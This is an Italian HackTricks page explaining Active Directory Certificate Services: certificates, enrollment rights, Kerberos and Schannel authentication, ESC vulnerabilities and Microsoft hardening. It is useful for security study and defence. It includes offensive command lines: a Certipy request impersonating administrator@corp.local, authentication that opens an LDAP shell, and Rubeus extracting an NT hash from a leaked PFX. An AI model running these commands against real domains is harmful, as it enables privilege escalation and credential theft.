# <span class="translation-source-anchor" id="ad-certificates"></span>Certificati AD

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="introduction"></span>Introduzione

### <span class="translation-source-anchor" id="components-of-a-certificate"></span>Componenti di un certificato

- Il **soggetto** del certificato ne indica il proprietario.
- Una **chiave pubblica** è abbinata a una chiave privata per collegare il certificato al suo legittimo proprietario.
- Il **periodo di validità**, definito dalle date **NotBefore** e **NotAfter** , indica la durata di validità del certificato.
- Un **numero di serie** univoco, fornito dall'autorità di certificazione (CA), identifica ogni certificato.
- L'**emittente** è la CA che ha rilasciato il certificato.
- **SubjectAlternativeName** consente di aggiungere nomi al soggetto, offrendo maggiore flessibilità nell'identificazione.
- I **vincoli di base** indicano se il certificato è destinato a una CA o a un'entità finale e definiscono le limitazioni d'uso.
- Gli **usi estesi delle chiavi (EKU)** definiscono gli scopi specifici del certificato, come la firma del codice o la crittografia delle email, tramite identificatori di oggetto (OID).
- L'**algoritmo di firma** specifica il metodo utilizzato per firmare il certificato.
- La **firma**, creata con la chiave privata dell'emittente, garantisce l'autenticità del certificato.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="special-considerations"></span>Considerazioni speciali

- I **nomi alternativi del soggetto (SAN)** estendono l'applicabilità di un certificato a più identità, aspetto essenziale per i server con più domini. Processi di rilascio sicuri sono fondamentali per evitare il rischio che gli aggressori si spaccino per altri manipolando la specifica SAN.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-authorities-cas-in-active-directory-ad"></span>Autorità di certificazione (CA) in Active Directory (AD)

AD CS riconosce i certificati delle CA in una foresta AD tramite contenitori designati, ciascuno con un ruolo specifico:<sup>[[4]](#references)</sup>

- Il contenitore **Certification Authorities** contiene i certificati delle CA radice attendibili.
- Il contenitore **Enrolment Services** descrive le CA aziendali e i relativi modelli di certificato.
- L'oggetto **NTAuthCertificates** include i certificati delle CA autorizzati per l'autenticazione AD.
- Il contenitore **AIA (Authority Information Access)** facilita la convalida della catena di certificati con certificati CA intermedi e incrociati.

### <span class="translation-source-anchor" id="certificate-acquisition-client-certificate-request-flow"></span>Acquisizione di certificati: flusso di richiesta del certificato client

1. Il processo di richiesta inizia quando i client individuano una CA aziendale.
2. Dopo aver generato una coppia di chiavi pubblica e privata, viene creata una CSR contenente una chiave pubblica e altri dettagli.
3. La CA valuta la CSR rispetto ai modelli di certificato disponibili e rilascia il certificato in base alle autorizzazioni del modello.
4. Una volta approvata, la CA firma il certificato con la propria chiave privata e lo restituisce al client.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="certificate-templates"></span>Modelli di certificato

Definiti all'interno di AD, questi modelli delineano le impostazioni e le autorizzazioni per il rilascio dei certificati, inclusi gli EKU consentiti e i diritti di registrazione o modifica, fondamentali per gestire l'accesso ai servizi dei certificati.<sup>[[4]](#references)</sup>

**La versione dello schema del modello è importante.** I modelli **v1** legacy (ad esempio, il modello integrato **WebServer** ) non dispongono di diversi controlli moderni. La ricerca **ESC15/EKUwu** ha dimostrato che nei **modelli v1** un richiedente può inserire nella CSR **criteri applicazione/EKU** che hanno **la precedenza su** quelli configurati nel modello, consentendo di ottenere certificati per l'autenticazione client, per agenti di registrazione, o per la firma del codice con i soli diritti di registrazione. Preferisci i **modelli v2/v3**, rimuovi o sostituisci i modelli predefiniti v1 e limita rigorosamente gli EKU allo scopo previsto.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="certificate-enrollment"></span>Registrazione dei certificati

Il processo di registrazione dei certificati viene avviato da un amministratore che **crea un modello di certificato**, che viene poi **pubblicato** da un'autorità di certificazione (CA) aziendale. In questo modo il modello diventa disponibile per la registrazione da parte dei client; per farlo, si aggiunge il nome del modello al campo `certificatetemplates` di un oggetto Active Directory.<sup>[[4]](#references)</sup>

Affinché un client possa richiedere un certificato, è necessario concedere i **diritti di registrazione** . Questi diritti sono definiti dai descrittori di sicurezza del modello di certificato e della CA aziendale. Perché una richiesta vada a buon fine, le autorizzazioni devono essere concesse in entrambi i punti.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="template-enrollment-rights"></span>Diritti di registrazione del modello

Questi diritti sono specificati tramite voci di controllo di accesso (ACE), che definiscono autorizzazioni come:<sup>[[4]](#references)</sup>

- **Certificate-Enrollment** e **Certificate-AutoEnrollment** , diritti associati ciascuno a GUID specifici.
- **ExtendedRights**, che consentono tutte le autorizzazioni estese.
- **FullControl/GenericAll**, che forniscono il controllo completo sul modello.

### <span class="translation-source-anchor" id="enterprise-ca-enrollment-rights"></span>Diritti di registrazione della CA aziendale

I diritti della CA sono descritti nel relativo descrittore di sicurezza, accessibile dalla console di gestione dell'autorità di certificazione. Alcune impostazioni consentono persino agli utenti con privilegi ridotti di accedere da remoto, il che può costituire un problema di sicurezza.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="additional-issuance-controls"></span>Controlli aggiuntivi sul rilascio

Possono essere applicati alcuni controlli, come:<sup>[[4]](#references)</sup>

- **Approvazione del responsabile**: le richieste restano in sospeso finché non vengono approvate da un responsabile dei certificati.
- **Agenti di registrazione e firme autorizzate**: specificano il numero di firme richieste su una CSR e gli OID dei criteri applicazione necessari.

### <span class="translation-source-anchor" id="methods-to-request-certificates"></span>Metodi per richiedere certificati

Certificati possono essere richiesti tramite:<sup>[[4]](#references)</sup>

1. **Windows Client Certificate Enrollment Protocol** (MS-WCCE), utilizzando interfacce DCOM.
2. **ICertPassage Remote Protocol** (MS-ICPR), tramite named pipe o TCP/IP.
3. L'**interfaccia web per l'iscrizione dei certificati**, con il ruolo Certificate Authority Web Enrollment installato.
4. Il **Certificate Enrollment Service** (CES), insieme al servizio Certificate Enrollment Policy (CEP).
5. Il **Network Device Enrollment Service** (NDES) per i dispositivi di rete, utilizzando il Simple Certificate Enrollment Protocol (SCEP).

Gli utenti Windows possono anche richiedere certificati tramite l'interfaccia grafica (`certmgr.msc` o `certlm.msc`) o gli strumenti da riga di comando (`certreq.exe` o il comando PowerShell `Get-Certificate`).

```bash
# Example of requesting a certificate using PowerShell
Get-Certificate -Template "User" -CertStoreLocation "cert:\\CurrentUser\\My"
```

## <span class="translation-source-anchor" id="certificate-authentication"></span>Autenticazione tramite certificato

Active Directory (AD) supporta l'autenticazione tramite certificato, principalmente mediante i protocolli **Kerberos** e **Secure Channel (Schannel)** .<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="kerberos-authentication-process"></span>Processo di autenticazione Kerberos

Nel processo di autenticazione Kerberos, la richiesta di un utente per un Ticket Granting Ticket (TGT) viene firmata con la **chiave privata** del certificato dell'utente. Il controller di dominio sottopone questa richiesta a diverse verifiche, tra cui la **validità**, la **catena** e lo **stato di revoca** del certificato. Le verifiche includono anche l'accertamento che il certificato provenga da una fonte attendibile e la conferma che l'emittente sia presente nell'**archivio certificati NTAUTH**. Le verifiche superate consentono il rilascio di un TGT. L'oggetto **`NTAuthCertificates`** in AD, reperibile in:

```bash
CN=NTAuthCertificates,CN=Public Key Services,CN=Services,CN=Configuration,DC=<domain>,DC=<com>
```

è fondamentale per stabilire la fiducia nell'autenticazione tramite certificato.<sup>[[4]](#references)</sup>

Dall'introduzione di **KB5014754** , l'autenticazione moderna Kerberos tramite certificato riguarda soprattutto la **forza dell'associazione**, non solo gli EKU.<sup>[[2]](#references)</sup> Nelle foreste con criteri di sicurezza rafforzati:

- Un certificato che contiene solo un **SAN UPN/DNS** potrebbe non essere più sufficiente per l'accesso.
- Il KDC preferisce un'**associazione forte**, in genere l'**estensione di sicurezza SID** (`1.3.6.1.4.1.311.25.2`) oppure un'associazione esplicita forte in `altSecurityIdentities`.
- Se il certificato non dispone di un'associazione forte, in modalità compatibilità i controller di dominio registrano **Kdcsvc Event ID 39/41** e in modalità di applicazione negano l'autenticazione.
- Nei percorsi di attacco misti, **ESC9/ESC16** sono rilevanti perché rimuovono l'estensione SID dai certificati emessi; gli operatori ricorrono quindi ad associazioni esplicite o ai formati SID negli URL SAN, quando il percorso di attacco lo consente.

### <span class="translation-source-anchor" id="secure-channel-schannel-authentication"></span>Autenticazione Secure Channel (Schannel)

Schannel facilita connessioni TLS/SSL sicure: durante l'handshake, il client presenta un certificato che, se convalidato correttamente, autorizza l'accesso.<sup>[[5]](#references)</sup> L'associazione di un certificato a un account AD può avvalersi della funzione **S4U2Self** di Kerberos o del **Subject Alternative Name (SAN)** del certificato, tra gli altri metodi.<sup>[[4]](#references)</sup>

Schannel è anche l'alternativa pratica quando **PKINIT** non è disponibile. Ad esempio, se un controller di dominio non dispone di un certificato **Smart Card Logon** idoneo, gli strumenti `certipy auth`/PKINIT potrebbero non riuscire a ottenere un TGT; lo stesso certificato può comunque essere utilizzabile per l’autenticazione e le operazioni LDAP tramite **LDAPS** o **LDAP StartTLS** .

### <span class="translation-source-anchor" id="ad-certificate-services-enumeration"></span>Enumerazione dei servizi certificati di AD

I servizi certificati di AD possono essere enumerati tramite query LDAP, che rivelano informazioni sulle **autorità di certificazione aziendali (CA)** e sulle relative configurazioni. È accessibile a qualsiasi utente autenticato nel dominio, senza privilegi speciali.<sup>[[4]](#references)</sup> Strumenti come **[Certify](https://github.com/GhostPack/Certify)** e **[Certipy](https://github.com/ly4k/Certipy)** sono usati per l’enumerazione e la valutazione delle vulnerabilità negli ambienti AD CS.<sup>[[6]](#references)</sup>

Tra i comandi per usare questi strumenti figurano:

```bash
# Enumerate trusted root CA certificates, Enterprise CAs, and web endpoints
Certify.exe cas

# Identify vulnerable templates and dump relevant permissions
Certify.exe find /vulnerable
Certify.exe find /showAllPermissions
Certify.exe pkiobjects /showAdmins

# Certipy 5.x enumeration focused on enabled/vulnerable templates
certipy find -enabled -vulnerable -hide-admins -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Save JSON/CSV output for offline review or BloodHound correlation
certipy find -json -output corp_adcs -u john@corp.local -p Passw0rd -dc-ip 10.10.10.10

# Request a certificate over the Web Enrollment endpoint or DCOM/RPC
certipy req -web -ca corp-CA -target ca.corp.local -template WebServer -upn john@corp.local -dns www.corp.local
certipy req -ca corp-CA -target ca.corp.local -template User -upn administrator@corp.local -sid S-1-5-21-...-500

# Use the issued certificate either for PKINIT or directly for LDAP Schannel auth
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10
certipy auth -pfx administrator.pfx -dc-ip 10.10.10.10 -ldap-shell

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

### <span class="translation-source-anchor" id="certify-enumeration-flags-and-pkinit-with-rubeus"></span>Opzioni di enumerazione di Certify e PKINIT con Rubeus

Le seguenti varianti del comando Certify mantengono filtri e opzioni di output distinti.<sup>[[6]](#references)</sup>

```bash
# Enumerate trusted root CA certificates, Enterprise CAs and HTTP enrollment endpoints
# Useful flags: /domain, /path, /hideAdmins, /showAllPermissions, /skipWebServiceChecks
Certify.exe cas [/ca:SERVER\ca-name | /domain:domain.local | /path:CN=Configuration,DC=domain,DC=local] [/hideAdmins] [/showAllPermissions] [/skipWebServiceChecks]

# Identify vulnerable certificate templates and filter for common abuse cases
Certify.exe find
Certify.exe find /vulnerable [/currentuser]
Certify.exe find /enrolleeSuppliesSubject   # ESC1 candidates (CT_FLAG_ENROLLEE_SUPPLIES_SUBJECT)
Certify.exe find /clientauth                # templates with client-auth EKU
Certify.exe find /showAllPermissions        # include template ACLs in output
Certify.exe find /json /outfile:C:\Temp\adcs.json

# Enumerate PKI object ACLs (Enterprise PKI container, templates, OIDs) – useful for ESC4/ESC7 discovery
Certify.exe pkiobjects [/domain:domain.local] [/showAdmins]

# Use Certipy for enumeration and identifying vulnerable templates
certipy find -vulnerable -u john@corp.local -p Passw0rd -dc-ip 172.16.126.128

# Enumerate Enterprise CAs and certificate templates with certutil
certutil.exe -TCAInfo
certutil -v -dstemplate
```

Rubeus può anche usare un certificato PFX protetto da password per l’autenticazione PKINIT e richiedere un TGT. L’opzione facoltativa `/getcredentials` richiede un ticket di servizio U2U e tenta di recuperare l’hash NT dell’account:<sup>[[7]](#references)</sup>

```powershell
Rubeus.exe asktgt /user:<USER> /certificate:C:\temp\leaked.pfx /password:<PFX_PASSWORD> /getcredentials /ptt
```

Per gli abusi di modelli e CA specifici di ESC, consulta [Escalation di dominio AD CS](ad-certificates/domain-escalation.md).

---

## <span class="translation-source-anchor" id="recent-vulnerabilities--security-updates-2022-2025"></span>Vulnerabilità recenti e aggiornamenti di sicurezza (2022-2025)

| Anno | ID / Nome | Impatto | Punti chiave |
|------|-----------|--------|----------------|
| 2022 | **CVE-2022-26923** – «Certifried» / ESC6 | *Escalation dei privilegi* tramite falsificazione dei certificati degli account macchina durante PKINIT. | La patch è inclusa negli aggiornamenti di sicurezza del **10 maggio 2022** . I controlli di audit e di associazione forte sono stati introdotti con **KB5014754**; gli ambienti dovrebbero ora essere in modalità *Full Enforcement* .  |
| 2023 | **CVE-2023-35350 / 35351** | *Esecuzione di codice da remoto* nei ruoli AD CS Web Enrollment (certsrv) e CES. | Le PoC pubbliche sono limitate, ma i componenti IIS vulnerabili sono spesso esposti internamente. La patch è disponibile dall’aggiornamento del **luglio 2023** del Patch Tuesday.  |
| 2024 | **CVE-2024-49019** – «EKUwu» / ESC15 | Con i **modelli v1**, un richiedente con diritti di registrazione può incorporare nella CSR **criteri applicativi/EKU** che hanno la precedenza sugli EKU del modello, ottenendo certificati per l’autenticazione client, per agenti di registrazione o per la firma del codice. | Corretta con la patch del **12 novembre 2024**. Sostituire o rendere obsoleti i modelli v1 (ad esempio il modello WebServer predefinito), limitare gli EKU allo scopo previsto e restringere i diritti di registrazione. |

### <span class="translation-source-anchor" id="microsoft-hardening-timeline-kb5014754"></span>Cronologia del rafforzamento della sicurezza Microsoft (KB5014754)

Microsoft ha introdotto una distribuzione in tre fasi (Compatibilità → Controllo → Applicazione) per abbandonare le associazioni implicite deboli nell’autenticazione tramite certificati Kerberos. A partire dall’**11 febbraio 2025**, i controller di dominio passano automaticamente alla **modalità di applicazione completa** se il valore del Registro di sistema `StrongCertificateBindingEnforcement` non è impostato. Microsoft ha successivamente aggiornato la cronologia, in modo che il ripiego alla modalità di compatibilità resti possibile fino all’aggiornamento della sicurezza del **9 settembre 2025** .<sup>[[2]](#references)</sup> Gli amministratori dovrebbero:

1. Installare gli aggiornamenti in tutti i controller di dominio e server AD CS (da maggio 2022 in poi).
2. Monitorare gli eventi ID 39/41 per rilevare associazioni deboli durante la fase di *controllo* .
3. Riemettere i certificati di autenticazione client con la nuova **estensione SID** oppure configurare associazioni manuali forti prima che l’applicazione blocchi quelle deboli.

### <span class="translation-source-anchor" id="operator-notes-for-hardened-forests"></span>Note operative per foreste con sicurezza rafforzata

- **Nel 2025 e negli anni successivi, ESC1/ESC6 da soli non raccontano più tutta la storia** . Se si richiede un certificato per un altro principal, di solito serve anche un elemento di associazione forte, ad esempio l’estensione SID o un’associazione esplicita.
- **ESC15 (EKUwu)** è utile soprattutto negli ambienti senza patch, perché trasforma modelli **v1** innocui, come **WebServer** , in certificati in grado di autenticare o fungere da agente di registrazione, inserendo **criteri applicazione**. PKINIT di Kerberos continua a valutare gli EKU, ma anche **LDAP Schannel** considera i criteri applicazione, mantenendo rilevanti gli abusi basati su LDAP.<sup>[[1]](#references)</sup>
- **ESC16** è un’impostazione a livello di CA: se la CA disabilita globalmente l’estensione di sicurezza SID, tutti i certificati emessi ricadono verso comportamenti di associazione più deboli, a meno che la catena di attacco non inserisca un SID tramite un altro formato supportato.
- **I diritti ESC7 sono distinti:** una concessione `ManageCA` alla CA può consentire modifiche a impostazioni come `EDITF_ATTRIBUTESUBJECTALTNAME2` (ESC6), mentre `ManageCertificates` disciplina l’approvazione delle richieste. Un Deny esplicito sui diritti di gestione dei certificati può bloccare questa procedura di approvazione anche in presenza di un Allow; prima di concatenare impostazioni e modelli, valutare le autorizzazioni ACL effettive della CA. Vedere [Valutazione delle ACL della CA di Microsoft](https://learn.microsoft.com/en-us/defender-for-identity/security-assessment-edit-vulnerable-ca-setting).

---

## <span class="translation-source-anchor" id="detection--hardening-enhancements"></span>Miglioramenti al rilevamento e al rafforzamento della sicurezza

* **Il sensore AD CS di Defender per Identity (2023-2024)** ora mostra valutazioni del livello di sicurezza per ESC1-ESC8/ESC11 e genera avvisi in tempo reale, ad esempio *“Emissione di un certificato per controller di dominio a un dispositivo non controller di dominio”* (ESC8) e *“Impedire la registrazione di certificati con criteri applicazione arbitrari”* (ESC15). Distribuire i sensori in tutti i server AD CS per sfruttare queste funzionalità di rilevamento.<sup>[[3]](#references)</sup>
* Disabilitare o limitare rigorosamente l’opzione **“Specifica nella richiesta”** in tutti i modelli; preferire valori SAN/EKU definiti esplicitamente.
* Rimuovere **Qualsiasi scopo** o **Nessun EKU** dai modelli, salvo quando strettamente necessario (per contrastare gli scenari ESC2).
* Richiedere l’**approvazione del responsabile** o flussi di lavoro dedicati per gli agenti di registrazione per i modelli sensibili (ad es., WebServer / CodeSigning).
* Limitare la registrazione Web (`certsrv`) e gli endpoint CES/NDES alle reti attendibili oppure proteggerli con l’autenticazione tramite certificato client.
* Applicare la crittografia della registrazione RPC (`certutil -setreg CA\InterfaceFlags +IF_ENFORCEENCRYPTICERTREQUEST`) per mitigare ESC11 (inoltro RPC). Il flag è **attivato per impostazione predefinita**, ma spesso viene disabilitato per i client legacy, riaprendo il rischio di inoltro.
* Proteggi gli **endpoint di registrazione basati su IIS** (CES/Certsrv): disabilita NTLM ove possibile oppure richiedi HTTPS + Extended Protection per bloccare i relay ESC8.

Valuta ESC11 sull'host che esegue la CA, che potrebbe essere un server membro del dominio anziché un controller di dominio. Leggi `InterfaceFlags` della CA attiva in `HKLM\SYSTEM\CurrentControlSet\Services\CertSvc\Configuration`; un valore illeggibile o mancante indica un risultato sconosciuto, non dimostra che la crittografia RPC sia disabilitata. Il bit `IF_ENFORCEENCRYPTICERTREQUEST` non impostato è un indizio di configurazione che richiede comunque un endpoint RPC di registrazione raggiungibile, credenziali coercibili e un modello di certificato utilizzabile. Per ESC8, una richiesta di autenticazione NTLM su HTTP da sola non basta: verifica che esista un endpoint di registrazione funzionante.

---

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [EKUwu: non un altro ESC di AD CS](https://trustedsec.com/blog/ekuwu-not-just-another-ad-cs-esc)
- [2] [KB5014754: modifiche all'autenticazione basata su certificati nei controller di dominio Windows](https://support.microsoft.com/en-us/topic/kb5014754-certificate-based-authentication-changes-on-windows-domain-controllers-ad2c23b0-15d8-4340-a468-4d4f3b188f16)
- [3] [Valutazioni della postura di sicurezza dei certificati - Microsoft Defender for Identity](https://learn.microsoft.com/en-us/defender-for-identity/security-posture-assessments/certificates)
- [4] [Certified Pre-Owned: abuso dei servizi certificati di Active Directory](https://www.specterops.io/assets/resources/Certified_Pre-Owned.pdf)
- [5] [Che cos'è l'autenticazione client SSL/TLS e come funziona?](https://comodosslstore.com/blog/what-is-ssl-tls-client-authentication-how-does-it-work.html)
- [6] [GhostPack/Certify](https://github.com/GhostPack/Certify)
- [7] [GhostPack/Rubeus](https://github.com/GhostPack/Rubeus)

{{#include ../../banners/hacktricks-training.md}}
